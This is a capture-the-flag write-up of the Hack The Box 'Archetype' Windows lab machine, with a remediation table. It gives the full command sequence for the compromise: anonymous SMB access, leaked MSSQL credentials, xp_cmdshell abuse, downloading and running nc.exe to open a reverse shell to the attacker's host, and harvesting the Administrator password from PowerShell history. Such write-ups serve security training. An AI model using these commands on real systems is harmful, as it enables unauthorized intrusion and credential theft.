# Archetype — Hack The Box

| Field | Value |
|-------|-------|
| Platform | Hack The Box |
| Operating system | Windows Server 2019 Standard |
| Difficulty | Very Easy |
| Category | Starting Point (Tier 2) |
| IP | 10.129.95.187 |
| Techniques | Anonymous SMB share, MSSQL `xp_cmdshell` RCE, reverse shell, PowerShell-history credential leak, WinRM |
| Writeup author | Samuel Sarmiento |

---

## Executive summary

Archetype is a standalone Windows server exposing SMB and Microsoft SQL
Server. An **anonymous SMB share** (`backups`) leaks a SQL Server
configuration file (`prod.dtsConfig`) containing the **plaintext
credentials of the `sql_svc` account**. That account is **sysadmin** on
MSSQL, so `xp_cmdshell` can be enabled to run OS commands, which is
turned into a reverse shell as `sql_svc` (user flag). Privilege
escalation comes from the **PowerShell console history**, where an
administrator had typed a `net use` command with the **Administrator
password in cleartext**. Logging in over **WinRM** as Administrator
yields the root flag.

**Attack chain:** `Recon -> anonymous SMB -> MSSQL creds -> xp_cmdshell RCE -> reverse shell (sql_svc) -> PowerShell history -> Administrator -> WinRM -> root`

---

## 1. Reconnaissance

```bash
nmap -p- --min-rate 5000 -n -Pn 10.129.95.187 -oA _work/allPorts
nmap -sCV -p135,139,445,1433,5985,47001,49664-49669 10.129.95.187 -oA _work/archetype_scan
```

Key findings:

| Port | Service | Note |
|------|---------|------|
| 135/139/445 | RPC / SMB | `smb-security-mode: account_used: guest` -> anonymous access |
| 1433 | MSSQL 2017 RTM | hostname ARCHETYPE, WORKGROUP (no domain) |
| 5985 / 47001 | WinRM | remote PowerShell (used for the final login) |

The nmap `smb-security-mode` script reporting `account_used: guest` is
the signal that SMB can be enumerated without credentials.

---

## 2. SMB enumeration — credential leak

List shares with a null session:

```bash
smbclient -L //10.129.95.187/ -N
```

Among the defaults (`ADMIN$`, `C$`, `IPC$`) there is a custom share
**`backups`**. Connect and pull its contents:

```bash
smbclient //10.129.95.187/backups -N
smb: \> ls
smb: \> get prod.dtsConfig
smb: \> exit
cat prod.dtsConfig
```

The config holds MSSQL credentials in cleartext:

```
Data Source=.;Password=***redacted***;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;...
```

- **User:** `ARCHETYPE\sql_svc`
- **Password:** `***redacted***` (Windows login -> use `-windows-auth`)

---

## 3. Exploitation — MSSQL xp_cmdshell → reverse shell

Authenticate to MSSQL with impacket:

```bash
impacket-mssqlclient ARCHETYPE/sql_svc:'***redacted***'@10.129.95.187 -windows-auth
```

Confirm sysadmin, then enable command execution:

```sql
SELECT is_srvrolemember('sysadmin');      -- returns 1
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;        RECONFIGURE;
EXEC xp_cmdshell 'whoami';                 -- archetype\sql_svc
```

Stage `nc.exe` on the attacker and open a listener:

```bash
cp /usr/share/windows-resources/binaries/nc.exe _work/
cd _work && python3 -m http.server 8000     # terminal A
nc -lvnp 9001                                # terminal B
```

Download and execute it from the SQL prompt (attacker IP = tun0):

```sql
xp_cmdshell "powershell -c cd C:\Users\sql_svc\Downloads; Invoke-WebRequest -Uri http://10.10.x.x:8000/nc.exe -OutFile nc.exe"
xp_cmdshell "C:\Users\sql_svc\Downloads\nc.exe -e cmd.exe 10.10.x.x 9001"
```

The listener pops a shell as `archetype\sql_svc`.

**User flag** (`C:\Users\sql_svc\Desktop\user.txt`): `***redacted***`

---

## 4. Privilege escalation — PowerShell history

PowerShell logs typed commands to a per-user history file. Read it:

```cmd
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

It contains:

```
net.exe use T: \\Archetype\backups /user:administrator ***redacted***
```

The `/user:administrator` password is the **Administrator** credential
for the box.

---

## 5. Administrator access & root

WinRM (5985) is open, so log in cleanly as Administrator:

```bash
evil-winrm -i 10.129.95.187 -u administrator -p '***redacted***'
```

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

**Root flag** (`C:\Users\Administrator\Desktop\root.txt`): `***redacted***`

---

## 6. Remediation

| Vulnerability | Severity | Recommendation |
|----------------|-----------|---------------|
| Anonymous SMB share exposing configs | High | Disable guest/null SMB access; restrict share permissions. |
| Plaintext credentials in `prod.dtsConfig` | Critical | Never store cleartext creds; use integrated auth / secrets manager. |
| SQL service account is sysadmin | High | Run the SQL service with least privilege; disable `xp_cmdshell`. |
| Admin password in PowerShell history | Critical | Avoid passing credentials on the command line; clear PSReadline history; use secure credential prompts. |

---

## 7. Lessons learned

- On Windows boxes, SMB + MSSQL is a classic first look; `account_used:
  guest` in nmap flags anonymous SMB.
- `xp_cmdshell` turns a sysadmin MSSQL login into OS command execution.
- Credential reuse and `ConsoleHost_history.txt` are extremely common
  Windows privesc paths — always read the PowerShell history.

## References

- [Impacket](https://github.com/fortra/impacket)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [HackTricks — MSSQL](https://book.hacktricks.wiki/)
